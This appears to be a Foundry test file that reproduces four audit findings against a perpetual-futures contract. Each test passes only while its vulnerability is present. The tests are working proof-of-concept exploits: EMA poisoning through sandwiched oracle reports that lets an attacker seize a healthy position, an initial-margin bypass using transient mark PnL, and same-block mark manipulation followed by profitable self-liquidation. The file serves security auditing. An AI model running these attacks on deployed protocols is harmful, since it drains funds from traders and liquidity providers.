// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96, WAD} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "../../../src/libraries/Structs.sol";
import "../../../src/libraries/Errors.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";
import {IProofUpdatable} from "@strobe/beacons/src/interfaces/IProofUpdatable.sol";
import {ECDSAVerifier} from "@strobe/beacons/src/verifiers/ECDSA/ECDSAVerifier.sol";

/// @title Repro_Accrual
/// @notice Foundry reproductions of four "accrual"-region audit findings at the pre-audit baseline.
///         Every test is written to PASS iff the vulnerability is PRESENT at this commit.
///
/// Background on the pricing used throughout (mock modules, see test/mocks/*):
///   fairPrice(amm, index, emaAmm, emaIndex) = avg(amm, max(index + emaAmm - emaIndex, 0))
///   funding(_, emas)                        = (emas.ammPrice - emas.index) * 1e18 / 2^96
///   priceImpact bound                       = +/-10% around emaAmm (frozen when dt == 0)
/// so the live mark gives the AMM price 50% weight, and calcEmas() returns the previous EMA
/// unchanged whenever dt == 0 (same block) or snaps fully to the newest observation when
/// dt >> emaWindow. Those two facts are the root of all four findings below.
contract Repro_Accrual is Base {
    Perp internal perp;
    IBeacon internal beacon;

    uint256 internal ownerPk;
    uint256 internal beaconNonce = 1;

    function setUp() public override {
        super.setUp();
        (beacon, perp,) = deployBeaconAndPerp();
        // Base sets the beacon's ECDSA signer to `owner` (== makeAddr("owner")); recover its key
        // so this harness can publish signed beacon reports the way a relayer would.
        (, ownerPk) = makeAddrAndKey("owner");
    }

    /* ------------------------------------------------------------------ helpers */

    function _openBigMaker(uint128 liquidity) internal returns (uint256 posId) {
        address m = makeAddr("bigMaker");
        uint128 margin = 100_000e6; // dwarfs any position value -> 100% maker init ratio always satisfied
        deal(USDC, m, margin);
        vm.startPrank(m);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        posId = perp.openMaker(
            OpenMakerParams({
                holder: m,
                margin: margin,
                tickLower: TICK_LOWER, // ~40
                tickUpper: TICK_UPPER, // ~60
                liquidity: liquidity,
                maxAmt0In: type(uint256).max,
                maxAmt1In: type(uint256).max
            })
        );
        vm.stopPrank();
    }

    function _openLong(address who, uint128 margin, int256 delta) internal returns (uint256 posId) {
        deal(USDC, who, margin);
        vm.startPrank(who);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        posId = perp.openTaker(
            OpenTakerParams({holder: who, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max})
        );
        vm.stopPrank();
    }

    /// @dev Publish a signed beacon report setting index() == idx (idx is 2^96-scaled, like INITIAL_INDEX).
    function _updateBeacon(uint256 idx) internal {
        uint256[] memory measurement = new uint256[](1);
        measurement[0] = idx;
        uint256 nonce = beaconNonce++;
        bytes memory inputs = abi.encode(measurement, nonce);

        ECDSAVerifier v = ECDSAVerifier(address(IProofUpdatable(address(beacon)).verifier()));
        bytes32 digest = v.digest(measurement, nonce);
        (uint8 sv, bytes32 r, bytes32 s) = vm.sign(ownerPk, digest);
        bytes memory proof = abi.encodePacked(r, s, sv);
        IProofUpdatable(address(beacon)).update(proof, inputs);
    }

    /// @dev isHealthy() replicated for readable in-test assertions.
    function _ratioPpm(Position memory p, uint256 markX96) internal pure returns (uint256) {
        int256 perpVal = int256(p.delta.amount0()) * int256(markX96) / int256(Q96);
        uint256 val = uint256(perpVal < 0 ? -perpVal : perpVal);
        int256 equity = int256(uint256(p.margin)) + perpVal + int256(p.delta.amount1());
        if (equity <= 0) return 0;
        return uint256(equity) * 1e6 / (val + 1);
    }

    /* ================================================================== rd1-H-03 */

    /// rd1-H-03 — refreshRatesAndEmas uses post-swap price
    /// accrue() computes the correct idle EMA from the PRE-swap price but discards it; refreshRatesAndEmas()
    /// then recomputes the stored EMA from the same base over the same idle dt using the POST-swap price.
    /// After a long idle period alpha -> 0, so the stored EMA snaps entirely onto the just-executed swap
    /// price and the next funding rate reflects a fabricated price history.
    function test_rd1_H_03_refresh_uses_post_swap_price() public {
        _openBigMaker(1e9);

        // Idle far longer than the 15-minute EMA window at a flat AMM/index price (~50).
        vm.warp(block.timestamp + 30 days);

        // A single buy moves the AMM up. With a correct EMA the stored ammPrice EMA would still weight the
        // pre-swap price (~50) across the whole idle window, leaving funding ~= 0. The bug instead attributes
        // the post-swap price to the entire elapsed period.
        _openLong(makeAddr("trader"), 10e6, 1e6);

        (,, uint256 ammAfter,) = perp.poolState();
        int256 fpd = int256(perp.rates().fundingPerDay);

        // The premium the stored EMA WOULD encode if it snapped fully to the post-swap AMM price.
        int256 postSwapPremium = (int256(ammAfter) - int256(uint256(INITIAL_INDEX))) * int256(WAD) / int256(Q96);

        // Bug present: funding equals the full post-swap premium (a correct impl would give ~0 after idle).
        assertGt(fpd, int256(0.1e18), "funding did not reflect post-swap price (would be ~0 if fixed)");
        assertApproxEqRel(fpd, postSwapPremium, 0.01e18, "stored EMA snapped to POST-swap price for full idle dt");
    }

    /* ================================================================== rd3-H-07 */

    /// rd3-H-07 — Transient Mark PnL Bypasses Initial Margin
    /// Right after a beacon index jump, the mark uses the new spot index while subtracting the lagging index
    /// EMA, inflating mark. openTaker() counts that transient mark PnL toward the initial-margin check, so a
    /// position that fails initial margin at the fair price opens successfully purely because of the jump.
    function test_rd3_H_07_transient_mark_pnl_bypasses_initial_margin() public {
        _openBigMaker(2e9);

        address attacker = makeAddr("attacker");
        uint128 margin = 7e6; // net-of-fees margin ~= 5.3e6: ~3.5% of a 3-perp (~150e6) position -> below 10% init
        int256 delta = 3e6;

        // Control: WITHOUT any beacon jump the exact same open is under initial margin and reverts.
        deal(USDC, attacker, margin);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        vm.expectRevert(MarginRatioTooLow.selector);
        perp.openTaker(OpenTakerParams({holder: attacker, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max}));
        vm.stopPrank();

        // Attack: jump the beacon index up in the same block (dt == 0 keeps the index EMA lagging), then the
        // identical open SUCCEEDS because transient mark PnL is credited toward initial margin.
        _updateBeacon(80 * Q96);

        deal(USDC, attacker, margin);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        uint256 posId =
            perp.openTaker(OpenTakerParams({holder: attacker, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max}));
        vm.stopPrank();
        assertEq(perp.ownerOf(posId), attacker, "attack open should have succeeded");

        // Let the index EMA converge (transient paper profit evaporates), then show the freshly opened
        // position now sits BELOW the 10% initial-margin ratio at the fair mark == AMM price. It was
        // under-collateralised from the start; only the transient mark let it through.
        vm.warp(block.timestamp + 2 hours);
        perp.touch();

        (,, uint256 ammNow,) = perp.poolState();
        uint256 ratio = _ratioPpm(perp.positions(posId), ammNow); // converged mark == AMM price
        assertLt(ratio, uint256(0.1e6), "position sits below initial margin with no adverse move (bypass)");
    }

    /* ================================================================== rd3-H-02 */

    /// rd3-H-02 — Sandwiched reports poison index EMA and enable wrongful taker backstops
    /// After idleness a relayer applies an EXTREME report over the full elapsed EMA interval (dt >> window
    /// snaps emaIndex to the extreme value) then restores a NORMAL beacon value. Because calcEmas() preserves
    /// the poisoned emaIndex at dt == 0, the mark collapses far below live oracle and AMM, and a HEALTHY long
    /// becomes backstoppable at the normal final beacon value — letting an attacker seize its NFT.
    function test_rd3_H_02_poisoned_index_ema_enables_wrongful_backstop() public {
        _openBigMaker(1e9);

        address victim = makeAddr("victimLong");
        uint256 posId = _openLong(victim, 10e6, 0.6e6); // healthy long, ~32% margin ratio at fair price

        // Idle past the EMA window with a flat beacon.
        vm.warp(block.timestamp + 30 days);

        address attacker = makeAddr("backstopper");

        // Sanity: at the true/current prices the long is healthy, so a backstop is impossible.
        vm.prank(attacker);
        vm.expectRevert(NotLiquidatable.selector);
        perp.backstopTaker(posId, 50e6, attacker);

        // Sandwich: extreme report -> touch (poisons emaIndex to ~200), then restore the normal value.
        _updateBeacon(200 * Q96);
        perp.touch();
        _updateBeacon(INITIAL_INDEX);

        // The poisoned emaIndex is preserved (dt == 0), so mark = avg(amm, index + emaAmm - emaIndex) collapses
        // to ~amm/2. The still-healthy long is now backstoppable at the NORMAL final beacon value: the attacker
        // supplies temporary margin, seizes the NFT, and can unwind at fair prices once the EMA reconverges.
        deal(USDC, attacker, 50e6);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), 50e6);
        perp.backstopTaker(posId, 50e6, attacker);
        vm.stopPrank();

        assertEq(perp.ownerOf(posId), attacker, "healthy long was wrongfully seized via poisoned index EMA");
    }

    /* ================================================================== rd3-C-02 */

    /// rd3-C-02 — Same-block mark manipulation enables profitable atomic self-liquidation
    /// The mark gives the live AMM price 50% weight while same-block accrual (dt == 0) freezes the EMAs. An
    /// attacker inflates the AMM, withdraws collateral against the inflated mark, reverses the manipulation,
    /// and is left with an undercollateralised position it can self-liquidate.
    function test_rd3_C_02_same_block_mark_manipulation_self_liquidation() public {
        _openBigMaker(2e9);

        address attacker = makeAddr("selfLiquidator");
        // Attacker opens a healthy 3-perp long (~12% margin ratio at the fair price).
        uint256 longId = _openLong(attacker, 20e6, 3e6);

        int128 withdraw = -12e6; // stripping 12 USDC leaves the long below its 5% liquidation ratio at fair price

        // Control: before any manipulation the withdrawal drops the long under its liquidation ratio and reverts.
        vm.prank(attacker);
        vm.expectRevert(MarginRatioTooLow.selector);
        perp.adjustTaker(AdjustTakerParams({posId: longId, marginDelta: withdraw, perpDelta: 0, amt1Limit: 0}));

        // Manipulate: open a large helper long in the same block. dt == 0 freezes the EMAs, so the live mark
        // tracks the inflated AMM price.
        uint256 helperId = _openLong(makeAddr("helper"), 80e6, 4e6);

        // Same withdrawal now SUCCEEDS against the inflated mark: attacker extracts 12 USDC it could not before.
        uint256 balBefore = SafeTransferLib.balanceOf(USDC, attacker);
        vm.prank(attacker);
        perp.adjustTaker(AdjustTakerParams({posId: longId, marginDelta: withdraw, perpDelta: 0, amt1Limit: 0}));
        assertEq(SafeTransferLib.balanceOf(USDC, attacker), balBefore + 12e6, "collateral extracted against inflated mark");

        // Reverse the manipulation (helper closes). The AMM/mark return to fair value and the stripped long is
        // now liquidatable — the attacker self-liquidates and collects the liquidation reward (M-03 pays fees
        // even on insolvent liquidations), netting a profit and leaving bad debt.
        vm.prank(makeAddr("helper"));
        perp.adjustTaker(AdjustTakerParams({posId: helperId, marginDelta: 0, perpDelta: -4e6, amt1Limit: 0}));

        vm.prank(attacker);
        perp.liquidateTaker(longId, attacker, 3e6); // reverts NotLiquidatable if the position were still healthy

        Position memory closed = perp.positions(longId);
        assertEq(closed.margin, 0, "stripped long was self-liquidated");
        assertEq(int256(closed.delta.amount0()), int256(0), "long fully closed by self-liquidation");
    }
}
